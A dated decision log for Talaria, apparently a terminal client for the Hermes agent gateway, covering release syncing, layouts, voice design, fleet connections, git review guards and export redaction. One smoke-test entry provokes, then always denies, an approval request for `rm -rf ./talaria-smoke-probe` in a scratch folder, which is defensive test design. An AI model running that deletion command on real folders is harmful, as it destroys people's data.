**Context.** On 2026-11-11 the operator said: "Default, but something about this seems inflexible as well. Can we not signal that there is a new version of hermes? Maybe somehow automatically update talaria based on hermes updates. I don't know, we are missing something in the talaria ecosystem that keeps talaria in sync with hermes. They are, at least currently, coupled and we should try to keep talaria working with the latest and maybe considering some sort of release making table. Such that anyone using it knows what release of each match." The same day the operator also said: "Agree, we don't want to request any updates to hermes if we can avoid it... we want talaria working with stock hermes, not a patched version." Those words are why a watcher may signal a new Hermes release. The watcher opens an issue titled "Hermes <tag> is ready to sync" when the pin move passes. The watcher opens an issue titled "Hermes <tag> needs a manual sync" when that preparation fails. A person opens the pull request titled "Sync with Hermes <tag>" from the link in the ready issue. This entry states no cadence for Hermes releases.

**Decision.** A sync pull request is reviewed and merged like any other pull request. The watcher opens an issue titled "Hermes <tag> is ready to sync" when the pin move passes. The watcher opens an issue titled "Hermes <tag> needs a manual sync" when that preparation fails. A person opens the pull request titled "Sync with Hermes <tag>" from the link in the ready issue. A merged sync ships in the next release. A patch release for it is cut when the operator asks, with a release card. The release tag is always the operator's. No agent pushes that tag.

**Changed on 2026-12-27 (the last two sentences).** An agent may push a release tag once the operator has said yes to that release. See [the entry of that day](#an-agent-may-push-a-release-tag-after-the-operators-yes).

**Rejected.** Treating the merge itself as a patch release with no release card. An agent pushing the release tag. Naming a Hermes release cadence the operator did not state.

**Revisit when.** The operator asks for that watcher to merge a pull request, or for an agent to push a release tag.

## 2026-11-04

### Optional workspace: one transcript body and independent terminal ownership

**Context.** The accepted layout decision in issue #473 and architecture decision
record 0013 require a full-screen workspace only when a client layout preference is
enabled. Finished output must still reach native scrollback once when it closes.

**Decision.** Keep preferences, size thresholds, panel transitions and `/layout`
argument parsing in the terminal-independent `talaria-core::layout` module. The
application owns the runtime state and passes it in `View`; terminal rectangles and
rendering remain in `talaria-tui`. Only `[ui] work_panel` is read in this change.
The preference pair leaves a place for the independent menu preference, but this
change draws no menu row and accepts no menu command.

The pager and workspace share transcript body rendering. The pager retains its
header, banners, search highlighting and footer. Ordered transcript entries can
hold either cells or rendered local output, so plain command output, context blocks,
checklists and subagent completions remain visible between cells in commit order.
The screen records commit callbacks sequentially instead of inferring their order
from the reducer's already-advanced commit counter. Uncommitted cells follow them.
Finished entries mirror the inline commit stream across session reloads; a reload
invalidates the render cache without dropping completed local output. Cache keys
include the entry's position because separate session sources can reuse a cell id.

Terminal workspace ownership is separate from temporary overlays. A picker or pager
inside the workspace returns to it without leaving the alternate screen or flushing
pending output. Returning inline, or an orderly quit, flushes finished output once.
The terminal module alone owns mode bytes, frame diffs and the pending line queue.
The workspace footer reuses today's live sections, excluding the streaming tail
and, while visible in the panel, the checklist. The composer, other live sections
and bottom status row retain their existing roles. Voice has no new location.

**Costs and revisit conditions.** Native scrollback and terminal search do not cover
the workspace's conversation. Pending output remains in memory until inline return
or orderly shutdown; memory grows with completed output, and a process crash can
lose that queue. Revisit if long workspace sessions need durable pending history.
The workspace follows the end; the pager remains the place for scrolling and search.

### Providers uses the shared picker and retains the setup state machines

**Decision.** All merges inventories by slug in catalogue, key-inventory and account-inventory
order; Keys keeps its existing saved-first label order. The frame shares geometry, row clipping,
details and footer placement with the model picker. A multi-method provider opens a chooser.
Existing card state derives the step text, and only a key card shows the saved key's last four
characters. Read-back never repeats a write; pending old reads are followed by a fresh read before
uncertainty clears. Failed inventory dependencies stay unknown, and offline retains known statuses.

Returning from setup restores the model picker only when Providers closes. The operator clarified
that successful read-back may change Set up to All when required to expose the first new model;
the filter and requested effort remain. Account-only targets absent from the catalogue retain
their earlier Accounts entry, so legacy direct entry and catalogue-backed model stubs stay distinct.

The assigned stack has no theme-file module. Add these three names to the forty-name picker ledger:

| Name | Role | Attributes |
| --- | --- | --- |
| `picker.badge.ready` | success | default |
| `picker.badge.saved` | muted | dim |
| `picker.setup.step` | primary | bold |

Setup cards continue to use the established `dialog.*` names. **Rejected.** Merging by display name,
key previews outside their card, automatically switching after setup, and changing credential write
semantics for presentation. **Revisit when.** The view colour card binds the forty-three names to
the theme catalogue, or Hermes changes the inventory identities and setup methods.

### Shared model picker frame and final element names

**Decision.** Follow the accepted search-first grouped picker in #474: view chips, one list,
below/side details, a scroll indicator and two footer rows. Keep the save `Scope` and `model_scope`
names; the independent list scope is `ListScope` and its controls are view chips. Starred routes
appear once, keyed by provider plus model. Badge priority is not listed, unavailable, rate limited,
not offered, then effort unknown. Typed browse facts, rather than painted badge wording, govern
availability and effort editing. `Catalog::rows` remains unchanged.

**Theme state.** Theme files (#485) had not merged at this card's base. The renderer uses the
existing terminal styles: bold headers, dim secondary text, reversed selection. The final forty
names below are a binding ledger for the theme work; this card adds no theme loader or token file.
The ten additions are marked added. Roles describe intent; attributes retain meaning without colour.

| Name | Role | Attributes |
| --- | --- | --- |
| `picker.background` | surface | default |
| `picker.border` | border | default |
| `picker.title` | primary | bold |
| `picker.title.qualifier` (added) | muted | dim |
| `picker.filter.background` | surface | default |
| `picker.filter.text` | primary | default |
| `picker.filter.placeholder` | muted | dim |
| `picker.filter.prompt` (added) | muted | dim |
| `picker.filter.match` | accent | bold |
| `picker.group.tab` | secondary | default |
| `picker.group.tab.selected` | accent | bold |
| `picker.group.header` | primary | bold |
| `picker.row.text` | primary | default |
| `picker.row.selected` | primary | reverse |
| `picker.row.disabled` | disabled | dim |
| `picker.row.description` | muted | dim |
| `picker.row.match` | accent | bold |
| `picker.badge` | secondary | default |
| `picker.badge.current` | success | default |
| `picker.badge.provider` | secondary | default |
| `picker.badge.effort` | info | reserved; no unsupported effort claim |
| `picker.badge.unknown` | muted | dim |
| `picker.badge.unavailable` | disabled | dim |
| `picker.badge.limited` (added) | warning | default |
| `picker.badge.setup` (added) | attention | default |
| `picker.marker.star` (added) | accent | default |
| `picker.detail.background` | surface | default |
| `picker.detail.divider` | border | default |
| `picker.detail.label` | secondary | default |
| `picker.detail.value` | primary | default |
| `picker.detail.help` | muted | dim |
| `picker.detail.warning` | warning | default |
| `picker.detail.title` (added) | primary | bold |
| `picker.detail.missing` (added) | muted | dim, italic |
| `picker.empty` | muted | dim |
| `picker.status.warning` (added) | warning | default |
| `picker.status.error` (added) | error | bold |
| `picker.scrollbar` | muted | dim |
| `picker.footer` | secondary | default |
| `picker.footer.key` (added) | accent | default |

**Rationale.** One search focus scales without taking a rail out of model-name space. Provider
identity, markers and warnings stay literal text. The pinned Hermes catalogue defaults reasoning
to true and has no exact supported levels or context window, so support remains unverified and
applied effort unknown. The side-details threshold is defined once in the picker geometry at
112 columns and 28 rows because the workspace layout rules have not merged at this base.
**Rejected.** Option B's provider rail, collapsible groups, duplicate starred routes, price ranking,
and deriving switching behavior from translated badge text. **Revisit when.** Hermes supplies
route-specific effort receipts, or the shared layout and theme catalogues merge and can own their
respective constants and the forty names above.

## 2026-11-01

### Voice architecture: workstation devices and Hermes speech services

**Amended 2026-12-28.** The under-100 ms cutoff in item 2 is
[no longer a release check](#voice-one-statement-only-settings-that-work-and-no-100-ms-check),
and the planned `transport`, `speech_scope`, `[voice.audio]` and `[voice.hermes]` settings are dropped.
[Client voice](../configuration.md#client-voice) has the settings that work.

**Context.** The operator locked issue #425 in comment 6568007530, adopting
the findings in comment 6502018614 with amendments. The lock was checked against
Talaria commit `3f6ea58e`, after #274, #275, #279 and #423 merged. The Hermes
pin remains v0.22.4 (`4d04303818b61bf3aa09278af48356315515965b`). The gateway
voice fallback from #279 uses the gateway's devices and cannot cancel speech
already playing. Client voice must also serve remote connections, Herdr panes
and Agent Client Protocol (ACP) sessions. This records planned v0.8.0 work,
not functionality shipped in v0.7.0.

**Decision.** Reuse Hermes's own voice stack for the selected profile. Build
the relay route first, with Talaria-owned local capture and playback helpers.

1. **Device boundary and speech service.** Talaria starts and owns small local
   helper programs for microphone capture and speaker playback. Add no Rust
   audio crates; retain the `no_audio_deps` guard. Speech recognition and
   synthesis use Hermes's profile settings through `POST /api/audio/transcribe`
   and `POST /api/audio/speak`. Hermes also offers WebSocket streaming at
   `/api/audio/transcribe-stream` and `/api/audio/speak-stream`. Relay use
   supports every provider Hermes supplies, including OpenAI and xAI for both
   recognition and synthesis, without Talaria storing provider keys.
   `GET /api/audio/voice-config` exposes profile speech settings for direct
   provider use, gated by Hermes's `voice.client_direct` (default true), and
   reports relay mode per speech direction when direct use is unavailable. Direct mode is
   a later latency improvement. Direct mode would put the profile's provider keys in Talaria's memory, which #279 deliberately avoided (P6-06 unit spec, section 1.9), so adopting it needs its own decision about where those keys may live. Defer Talaria-side `[voice.stt]` and
   `[voice.tts]` settings until Hermes cannot supply a needed provider.
   An external voice daemon may become an optional adapter once its job-scoped
   stop confirms output is quiet.
2. **Cancellation.** Cut local output without a network call on the stop path;
   invalidate pending synthesis and queued audio before opening the microphone.
   Call the per-operation counter an **audio epoch**, distinct from the existing
   connection generation. Only an output-quiet acknowledgement permits new
   capture. The under-100 ms cutoff is a release check measured on a real macOS
   device during the release session, not a claim established by this record.
3. **Spoken rendering.** Preserve `strip`; add deterministic `digest`,
   `/voice mode full|summary|alerts` and `/voice stop`, without another model
   call. Full maps to `strip` plus reply speech; summary to `digest` plus reply
   speech; alerts suppresses reply speech and retains the renderer. The
   unknown-option notice in `crates/talaria-core/tests/voice_commands.rs` may
   change to include `stop` and `mode`; #427's stop condition is amended.
4. **Remote connections.** Microphone and speaker always stay on the workstation.
   Sending audio to a remote gateway relay, or fetching its client voice
   settings, requires opt-in. Refuse legacy `voice.record` / `voice.tts` on
   remote connections. That refusal is not yet in the merged v0.7.0 code;
   #476 owns the v0.7.1 correction.
5. **Fleet routing.** Bind the target when recording starts: selected queue item,
   else selected fleet row, else foreground session. Put the transcript in that
   row's reply editor; Enter dispatches through the row's own backend. Reuse
   the merged `FleetBackend`, `RowKey`, `NeedSlot::External`, `ExternalCommand`
   and `HerdrClient` interfaces. Permission answers always require Enter.
   A changed or stale target never redirects a transcript to the new focus.
6. **Blocked Herdr panes.** After Enter, a transcript may answer a blocked pane
   through the merged `HerdrClient::answer` path, exactly like a typed fleet
   reply. Accept the Herdr pane id as the routing identity used by typed replies.
7. **Spoken alerts.** Add a `speech` channel beside `bell` and `desktop` under
   `[notifications]`. Reuse `FleetAttention`'s once-per-need alerting and quiet
   windows. Do not add a separate `[voice] announce_needs_you` switch.
8. **Transcripts and compatibility.** Client transcripts are drafts by default.
   This contract names the client setting `client_submit_mode` to distinguish
   it from the gateway's `voice.submit_mode`, whose behaviour stays unchanged.
   Give the client path its own state machine; retain #279's gateway behaviour
   and share the status display. A new `[voice] backend` key defaults to
   `hermes-gateway` when absent; older binaries ignore it with a notice.
   Correct #426, #427 and #428 to the merged interface names before they start.

**Rationale and rejected alternatives.** The five design choices balance latency,
dependency footprint, failure modes and cross-session use as follows.

| Question | Selected approach and trade-off | Rejected or deferred alternative |
|---|---|---|
| Audio boundary | Managed local helpers plus Hermes relay keep Rust dependencies small and profile settings authoritative; executable/device preflight and an extra relay hop remain necessary. | Rust audio crates add native build dependencies and break the guard. Talaria provider adapters duplicate Hermes settings and credentials. A daemon awaits a proven stop contract. |
| Barge-in | Local cutoff covers buffered audio even while synthesis is pending; helpers must prove quiet output within the budget. | Server-only cancellation depends on network latency and cannot flush local buffers. |
| Speech | Deterministic strip/digest adds no model latency or dependency; digest must limit itself to observed content and reported outcomes. | Automatic model summaries add latency and can invent claims; raw Markdown stripping alone loses structured results. |
| Remote | Workstation devices plus an explicitly selected relay reuse profile credentials; route authentication and availability still need verification. | Remote legacy methods operate the wrong devices. Direct provider mode is deferred until relay behaviour is established. |
| Fleet | Capture-time binding and row-owned draft/Enter delivery reuse every backend's existing reply path; stale targets require a not-sent result. | Resolving focus after transcription risks misdelivery. A second voice fleet registry duplicates authority. |

**Trait contract for the implementation issues.** These are planned interfaces,
not existing compiled APIs. `talaria-core` owns pure client phases, target tokens,
audio epochs, rendering and policy. `talaria-app::voice` owns device and service
input/output; workers return correlated outcomes through the application event
channel. Audio frames use bounded worker streams. The client state sequence is
`Idle -> Recording -> Transcribing -> Submitting -> Speaking -> Idle`, with
interruption invalidating the audio epoch; a draft returns to idle without
submission. The legacy gateway state machine remains separate.

The adopted signatures below use owned value types. `Job` carries the immutable
fleet target, capture/utterance id and audio epoch. `AudioStream` carries signed
16-bit pulse-code modulation (PCM) frames and the actual sample rate/channels.
`VoiceFuture<T>` is a boxed, pinned, `Send + 'static` future returning
`Result<T, VoiceError>`. `CancellationToken` is the worker cancellation token.

```rust,ignore
pub trait VoiceBackend: Send + Sync {
    fn capabilities(&self) -> VoiceCapabilities;
    fn dispatch(&self, job: Job, command: BackendCommand,
        cancel: CancellationToken) -> VoiceFuture<()>;
    fn close(&self) -> VoiceFuture<()>;
}
pub trait AudioTransport: Send + Sync {
    fn probe(&self) -> VoiceFuture<AudioCapabilities>;
    fn start_capture(&self, job: Job, spec: CaptureSpec,
        cancel: CancellationToken) -> VoiceFuture<CaptureSession>;
    fn start_playback(&self, job: Job, audio: AudioStream,
        cancel: CancellationToken) -> VoiceFuture<Box<dyn PlaybackHandle>>;
    fn close(&self) -> VoiceFuture<()>;
}
pub trait CaptureHandle: Send + Sync {
    fn finish(&self) -> VoiceFuture<()>;
    fn cancel(&self) -> VoiceFuture<()>;
}
pub trait SttProvider: Send + Sync {
    fn transcribe(&self, job: Job, audio: AudioStream,
        cancel: CancellationToken) -> VoiceFuture<Transcript>;
}
pub trait TtsProvider: Send + Sync {
    fn synthesize(&self, job: Job, text: String,
        cancel: CancellationToken) -> VoiceFuture<AudioStream>;
}
pub trait PlaybackHandle: Send + Sync {
    fn stop(&self) -> VoiceFuture<Stopped>;
    fn finished(&self) -> VoiceFuture<PlaybackOutcome>;
}
```

`SttProvider` (speech-to-text) and `TtsProvider` (text-to-speech) initially adapt
Hermes's relay, not independent Talaria provider configuration. Dispatch starts
cancellable work and returns acceptance; it does not await a conversation.
`CaptureSession` contains an audio stream and capture handle; finish closes it
cleanly, while cancel discards it and reaps the helper. `PlaybackHandle::stop`
signals cutoff immediately, independently of synthesis, and resolves `Stopped`
only after output is quiet. Cancelling before a handle exists also invalidates
the pending operation. Late results cannot recreate an interrupted operation.
The gateway fallback never fabricates local instant-stop capability.

The [planned configuration contract](../configuration.md#planned-client-voice-for-v080)
contains the new keys and distinguishes them from v0.7.0 settings.

**Outside this decision.** Full-duplex speech-to-speech, where one model listens
and talks while handing requests to the agent, needs a separate exploration.
Hermes already offers `voice.voice_chat_mode: gpt-live` for OpenAI live voice;
its default is `chained`. NVIDIA PersonaPlex and xAI's Grok Voice Agent are
candidates for that separate design.

**Revisit when.** Hermes cannot supply a needed provider; relay latency warrants
direct mode; helper latency or packaging warrants native audio dependencies; or
an optional daemon proves job-scoped output-quiet cancellation. Those changes
need a new decision. Implementation and real-device release checks remain open.

## 2026-10-29

### Distribute verified archives and review tap changes

**Decision.** Ship separate macOS and statically linked musl Linux archives for
both architectures. Attach checksums and provenance to GitHub Releases, and
propose final-release Homebrew formula updates as pull requests for the operator.
Do not publish to package registries.

**Rationale.** Static Linux binaries avoid a distribution-specific glibc floor;
reviewing tap changes catches formula mistakes before users install them.

**Revisit when.** A supported dependency cannot build for musl.

### Defer Apple notarisation

**Decision.** Release macOS archives without Developer ID signing or
notarisation for now; explain the browser quarantine mark in the install guide.

**Rationale.** Notarisation requires an Apple signing identity and operator
setup. Homebrew and command-line downloads do not add the browser quarantine mark.

**Revisit when.** Signing and notarisation become an approved release requirement.

## 2026-10-26

### Accepted — configuration travels over the dashboard REST API

**Decision (accepted 2026-12-12).** Talaria reads the whole configuration with `GET /api/config`
and writes only changed keys with `PUT /api/config`. Each request uses a fresh `native-http`
ticket scoped to the profile. The ticket identifies the profile without a query parameter.
Talaria takes the schema and defaults from `GET /api/config/schema` and `GET /api/config/defaults`.
It keeps socket `config.set` only for the session and display keys Hermes accepts there and
never sends `config.set key=model`. Talaria masks secrets itself. The operator approved this
decision for reviewed removal of saved approvals in issue #842.

**Rationale.** Exploration #249 refuted the handoff's reading "reads values with `config.get`, writes with `config.set`": the socket refuses every schema key (rows C06, C08), while the REST pair covers the whole file and round-trips cleanly (C15, C17, C19). See `docs/analysis/2026-10-26-hermes-configuration-surface.md`.

**Rejected alternatives.** Socket-only configuration (it cannot reach schema keys); `PUT /api/config/raw` (it replaces the whole document and loses Hermes's default-stripping); two writers for the same key (the socket and REST could race on one file).

**Revisit when.** A Hermes release adds schema keys to canonical `config.get` and `config.set`, or adds redaction to `GET /api/config`.

### The doctor confirms a gateway restart by a new instance id

**Decision.** The doctor (issue #254) always asks before restarting. At confirmation it reads
the gateway identity again and sends nothing if the ready instance changed. An accepted or
uncertain restart request starts bounded identity polling; only a new ready instance proves
success. The running-work counts describe the moment the confirmation opened.

**Rationale.** The gateway's action registry disappears with the old process, so an HTTP success
or an action-status response cannot prove that its replacement became ready. Re-counting work
at confirmation would require another confirmation whenever the counts changed.

**Accepted read side effect.** Hermes may create its per-install identity file (`install_id`) on the first
status-page read. The doctor accepts that gateway bookkeeping; it neither reads nor outputs
the identity, and never writes Hermes configuration or runs an ensure command.

**Rejected.** Treating HTTP success as restart success, polling the old process's action registry,
or silently restarting a gateway that serves only one profile.

**Revisit when.** Hermes exposes a restart receipt that survives the restart.
### Profiles explain gateway state and delegate changes to Hermes

**Decision.** The profiles overlay and command join the folder roster, control-socket discovery,
and optional public host status. Discovery decides served and runtime-parked states; host status
only refines the remaining reasons. Talaria prints corrective commands and never executes them.
Only profile creation, description, soul, and an explicitly confirmed rescan are writable here.

**Rationale.** Hermes owns configuration and service lifecycle. A status endpoint failure must not
hide the gateway's authoritative answer or silently turn an operator stop into a runtime failure.
Soul writes require a fresh comparison; conflicting edits remain in memory for explicit review.

**Revisit when.** Hermes publishes a unified profile-state endpoint or changes its profile authority.

### The phase 3 smoke suite answers only the approval it provoked, and only by denying it

**Decision.** The `needs-you` step of `smoke run --suite phase3` (issue #248) launches one background prompt that asks for `rm -rf ./talaria-smoke-probe` inside the scratch `probe` folder, waits for the fleet to list the request, starts Talaria, opens the fleet view with `alt+a` and types only the digit that the card shows beside `deny`. It never approves, never answers another session's request, and never sends the auto-approve flag, `/permissions` or `/yolo`.

**Rationale.** Denying is the one answer that changes nothing outside the scratch folder, and the probe folder that must still exist afterwards proves the command did not run. A request the step leaves behind is denied by Hermes after 300 s.

**Rejected alternatives.** Approving the probe (it would delete a folder on an operator's say-so that the suite gave itself); answering whatever request is first in the queue (it could belong to real work); skipping the answer (the waiting request would block the next run's `fleet-quiet`).

**Revisit when.** Hermes offers a per-request approval id the suite could aim at, or the suite needs to prove an approval path.

### The review is local git and gh, behind fixed names and guards

**Decision.** The review of a session's folder (issue #245) opens with `v` in the fleet view and `/changes` in the foreground, because Hermes owns `/review` and `/diff`. It offers two scopes: uncommitted changes, where every action works, and the branch's commits, which are read-only for every action, push and pull request included. Discard works on one file, and since 2026-12-29 on [one hunk](#a-hunk-is-discarded-only-when-every-other-byte-of-the-file-stays), after a second keypress; there is no discard-all. Pull requests are always drafts, pushed with an explicit `origin refs/heads/<b>:refs/heads/<b>` refspec, never forced, never from a detached head, the default branch (`main` and `master` always count) or the base, and never when the default branch is unknown. Commit hooks and clean, smudge and process filters run with the operator's configuration (diff drivers and `core.fsmonitor` are disabled); hooks, filters and `gh` are exempt from the allow-listed environment rule and get the process environment plus fixed keys.

**Rationale.** Hermes has no git method and its Desktop does this work in the client. Draft-only, never-forced pushes and per-file discard keep every action recoverable or confirmed. Disabling filters would break Git LFS, and hooks and signing are the operator's own commit; a session's agent can write the repository's config, so that is recorded as an accepted risk, and the commit editor shows how many hooks are active.

**Rejected alternatives.** Hermes's REST routes `/api/git/review/*` (loopback-only Talaria would need a second authenticated client, and they blank the operator's git configuration); `/review` or `/diff` as names; discard-all; ready pull requests; pushing from the branch view; disabling filters as Hermes's own plumbing does.

**Revisit when.** The operator asks for filters to be disabled (the issue's operator question 2), Hermes offers a git method on the gateway, or ready pull requests are wanted.

### Background launch submits an ordinary turn

**Decision.** `talaria --bg` and the fleet view's `n` and `w` (issue #241) submit the prompt with exactly `session_id`, `text` and `submission_id` (plus `profile` when routed): never `finite` and never `unattended`, so an approval in the background turn waits in the fleet view's needs-you queue.

**Rationale.** A finite turn resolves dangerous commands at once (deny by default) and answers clarifications as undelivered, so a background agent could never ask the operator anything; `unattended` would approve everything. Unanswered approvals still fail closed after Hermes's `approvals.timeout`.

**Rejected alternatives.** A finite turn, which silently denies; an unattended turn, which silently approves; a per-launch approval flag, which Hermes does not offer.

**Revisit when.** Hermes offers an approval policy per session.

### Worktrees live in .worktrees/talaria-* and are recorded in git config

**Decision.** A worktree launch creates `<main root>/.worktrees/talaria-<slug>` on the branch `talaria/<slug>` (`-2` to `-99` on a clash), from the freshly fetched `origin/<default branch>` commit, with `--no-track`, ignored through `info/exclude` rather than `.gitignore`. Its record (path, base, base commit, whether the base was fetched, profile, creation time, then the session id) is written under `branch.talaria/<slug>.talaria-*` in the repository's own git config. Folders listed in `.worktreeinclude` are linked to the main checkout's, files copied. These follow settled decisions of the issue; the operator's answers to its questions 1 (location, prefix, linked folders) and 2 (living with Hermes's sweep rather than copying its lock format) are recorded on #215 and were open when this was written.

**Rationale.** The same folder as Hermes's own `-w` and Desktop lets `hermes worktree list`, `prune` and `restore` see Talaria's trees; the `talaria` prefixes keep Hermes's 24-hour tier and orphan-branch pruner away from them. A record in git config travels with the repository, survives a restart and disappears with `git branch -D`; no Talaria state file is needed. Linking large ignored dependency folders costs no disk or time.

**Rejected alternatives.** `.claude/worktrees/`, which Hermes's tooling does not see; a folder outside the repository; a Talaria state file; copying `.worktreeinclude` folders.

**Revisit when.** Hermes's sweep removes a tree a session is still working in, or Hermes offers a worktree method on the gateway.

### Open in new pane types the attach command into a shell

**Decision.** Split a shell pane, then type the exact running binary's quoted attach command.
Keep focus in the current pane by default and leave the new pane open after a typing failure.

**Rationale.** Herdr splits without a command, and a shell keeps startup errors visible and the
pane reusable. Two viewers of the same Hermes session are normal; an existing peek stays open.

**Rejected.** Executing Talaria directly in a tmux pane, where an exit hides errors; tmux's
`split-window -k`, which leaves a dead pane and requires newer tmux versions.

**Revisit when.** Herdr's split accepts a command and keeps the pane usable after an error.

### The fleet view peeks on its own connection

**Decision.** The fleet overlay (issue #240) peeks one session at a time on a profile-scoped link of its own, opened with the launch's connection service for the row's profile and never starting a gateway; it is reused for rows of the same profile, replaced for another profile, and closed with the overlay. Space attaches with `session.resume {session_id, display_projection: true}`; moving the cursor never does; a move or a close detaches with exactly `{session_id, subscription_id}`, never `end_reason`. A reply is a queued `prompt.submit`; a stop is `x` twice, then `session.interrupt` with the attached generation after open approvals are denied. On this link, server requests of the masked kinds become the peek's card; every other kind is ignored, never refused. The foreground row is never attached a second time: it uses the foreground's own paths. All peek work runs on one worker task that owns the peek, so effects keep their order and the app loop never waits.

**Rationale.** Replying, answering and stopping need an attachment (`Only attached viewers can reply or answer` in `LEARNINGS.md`); the foreground link must keep only the foreground's events, and the fleet link must stay free of attachments. An error answer on a secondary viewer would skip a request for every window (`Never refuse a server request on a secondary connection`). This makes two exceptions to draft decision 0007: point 2 (a third connection while the overlay has a peek open) and point 3 (ignoring, not refusing, the requests the peek cannot show).

**Rejected alternatives.** Tracking a same-profile peek on the foreground link (needs the app loop to route events by session). Attaching through the fleet link (it would then receive the session's events and requests and break its read-only rule). Declaring `server_requests: false` on the peek link (the canonical gateway writes requests to every attached transport regardless).

**Operator decisions.** Issue #240's question 1 asks the operator to accept this third connection and the ignore rule; it is open as of this entry, and the design above is the specification's, not an operator's choice.

A session whose history is too large for one message is attached a second time without it, since 2026-12-29
([why](#older-history-is-put-in-only-where-both-parts-are-known-to-meet)).

**Revisit when** the foreground link can route events by session, or the operator answers question 1 differently.

### Status line subagent counts come from the session's own tree

**Decision.** After one successful list, or when listing is unavailable, the status line uses
the foreground session's subagent tree for live and terminal counts. Until then it keeps the
usage count and shows zero terminal children.

**Rationale.** Hermes v0.22.4 `gateway/session_usage.py` derives `active_subagents` from
`async_delegation.active_count()`, which counts background delegations across the gateway.
Keeping that value after hydration would present other sessions' work as this session's work.

**Rejected.** Retaining the gateway-wide count after this session's tree is available.

**Revisit when.** Hermes supplies a per-session count with matching lifecycle semantics.

### The fleet registry reads instead of attaching

**Decision.** The fleet registry (issue #239) learns about sessions nobody in this Talaria is attached to only through reads with no side effect on a live session: `session.list` (membership and labels), `session.active_list` (liveness), `approval.pending` (what a waiting session asks) and `session.events.since` (how a turn that just ended finished). Sessions this Talaria is attached to (today the foreground session) are reported by their owner as a `SubscribedView` built from its `SessionState`. Two architecture rules are adapted for unattached sessions: a `snapshot_required` reply means the outcome is `Unknown`, never a `session.resume`; replies from a replaced connection are still dropped, by link generation, in the service.

**Rationale.** Every attach cancels a pending close and re-reads the profile's settings, so attaching every session would change Hermes's own housekeeping. (Corrected on 2026-12-29: this entry also said that every attach returns the whole history. Hermes honours `omit_messages` since v0.23.0, and the rest of the reason stands.) Unattached state is coarser (a sudo or secret prompt reads `working`; polled approvals carry no execution generation), so such items are never answered as they stand.

**Rejected alternatives.** Attaching every session (cost and side effects above). Polling only, without `sessions.changed` (new sessions and finished turns would wait for a timer).

**Revisit when** Hermes has an attach that leaves a pending close and the settings alone, or publishes a "session started waiting" signal.

### A long-lived host-scoped fleet connection

**Decision.** The fleet service holds one host-scoped interactive connection beside the foreground link for the life of an interactive launch, started after the first frame and never in `-p` mode (`crates/talaria-app/src/fleet/`). If the gateway refuses the host-scoped ticket it covers the foreground profile only and says so; every reconnect asks for host scope again. It polls `session.active_list` every 2 s for profiles with a waiting or working session, every 4 s for the others, spread evenly, and rediscovers profiles every 30 s (`[fleet]` in the configuration file). It attaches to no session, so Hermes sends it no server request; one that arrives anyway is refused at once with Talaria's not-supported reply, whatever the request's kind, and noted once per connection. That is an exception to point 3 of draft decision 0007 (Talaria answers every server request).

**Rationale.** Listing other profiles needs a host-scoped ticket; the foreground link is profile scoped and the session picker's side connection is short-lived with no event stream, and the registry needs `sessions.changed` and heartbeats. The two-tier cadence keeps a new approval in an idle profile within about 4 s without relying on change events, at 7.5 calls a second for 30 idle profiles.

**Rejected alternatives.** Host-scoping the foreground link (changes every foreground request shape). Hot polls only (an idle profile's first new turn would rely on `sessions.changed`, and a short turn can start and end between polls).

**Operator decisions.** Issue #239 asks the operator two questions this entry depends on: whether this second long-lived connection is accepted as a further exception to draft decision 0007 (question 1, a merge gate), and whether the 2 s, 4 s and 30 s cadence is acceptable (question 2). Both are open as of this entry; the defaults above are the specification's, not an operator's choice.

**Revisit when** the foreground link becomes host scoped, or the operator answers question 1 or 2 differently.

### One alert gate for every alert source

**Decision.** Every alert Talaria writes to the terminal passes one rate limit. The foreground alerts of `crates/talaria-core/src/attention.rs` and the background fleet alerts of `crates/talaria-core/src/fleet_attention.rs` share the gate in `crates/talaria-core/src/alert_gate.rs`, which holds a two second window and admits a new alert only when the window has passed or the new alert is more urgent than the last one (needs you, then failed, then done). A dropped alert is not queued: the status-line counters keep what it carried.

**Rationale.** Two sources with two limits ring twice in a burst, and a burst of bells is what makes people turn notifications off. One gate is also the only place that knows both sources, so the rule is stated once and tested once (`crates/talaria-core/tests/alert_gate.rs`).

**Rejected alternatives.** A limit per source: two sources still ring together. A queue of dropped alerts: it replays the noise later, at a moment the operator did not ask for. Leaving each tracker with its own window: the two windows drift apart and the pair cannot be tested.

**Revisit when** an alert must never be dropped, for example a separate urgent channel for a request that blocks a background turn.

## 2026-10-25

### Side connection for the session picker

**Decision.** The session picker lists every served profile, renames picker rows and exports over a second WebSocket with a host-scoped interactive ticket, no session tracking and no reconnect loop (`crates/talaria-app/src/side_connection.rs`, `crates/talaria-app/src/directory.rs`). It opens when the picker or `/export` first needs it and closes when the picker closes. It refuses every server request with the refusal the foreground gives a kind it does not support. When the host scope is refused it falls back to a profile-scoped ticket, and the picker lists the foreground profile only and says why. This is an exception to decision 2 of architecture decision 0007 (one connection per Talaria process). Issue #231.

**Rationale.** The foreground link is profile scoped, so it cannot list other profiles; a host-scoped foreground link would put a `profile` key on every foreground call and change its tested wire shapes. An export reply over 8 MiB closes the connection that receives it, so it must never be the foreground link, and a slow list of many profiles must never hold up a keystroke or an event in front.

**Rejected alternatives.** A host-scoped foreground link (changes every foreground request). Listing the foreground profile only (the picker exists to cross profiles). Opening the side connection at launch (a second socket for every session, used or not).

**Revisit when** Hermes lets a profile-scoped connection list other profiles, or a second feature wants a connection of its own.

### Adopt-and-retry for session renames

**Decision.** A rename of a picker row Talaria holds no fences for is prepared against revision zero (`seed_untracked`). When Hermes refuses it with `revision_conflict`, Talaria retries once at the revision Hermes named, with a new request id, and stops after a second refusal. The loop builds and settles every rename and branch request with the one `MutationLedger` it holds, so a request id is never used twice in a process; the executor only sends.

**Rationale.** Learning a row's fences would take `session.resume`, which attaches a viewer and refreshes the session's policy. In a terminal picker the operator has just typed the title they want, so the first attempt at a seeded revision is a probe, and Hermes's own source expects one retry without a re-read. A lost race still ends in a plain message.

**Rejected alternatives.** Resuming the row to read its fences (side effects on another session). No retry, as Hermes Desktop does (a seeded rename would fail once every time). Letting the ledger travel with the effect while a stand-in served the loop (the stand-in counted request ids from `m1` again, so a compaction or a rewind during the call could reuse an id).

**Revisit when** `session.list` rows carry their revision.

### Exports are redacted by default

**Decision.** `/export` and the picker's export dialog send `redact: true` unless the operator turns it off with `/export --no-redact` or `x` in the dialog. The default is the one constant `talaria_core::directory::export::REDACT_BY_DEFAULT`. An export never overwrites a file, is written with mode 0600, and a file name from Hermes that cannot be used falls back to `hermes_session_<id>.<extension>` with the id reduced to ASCII letters, digits, `-` and `_`.

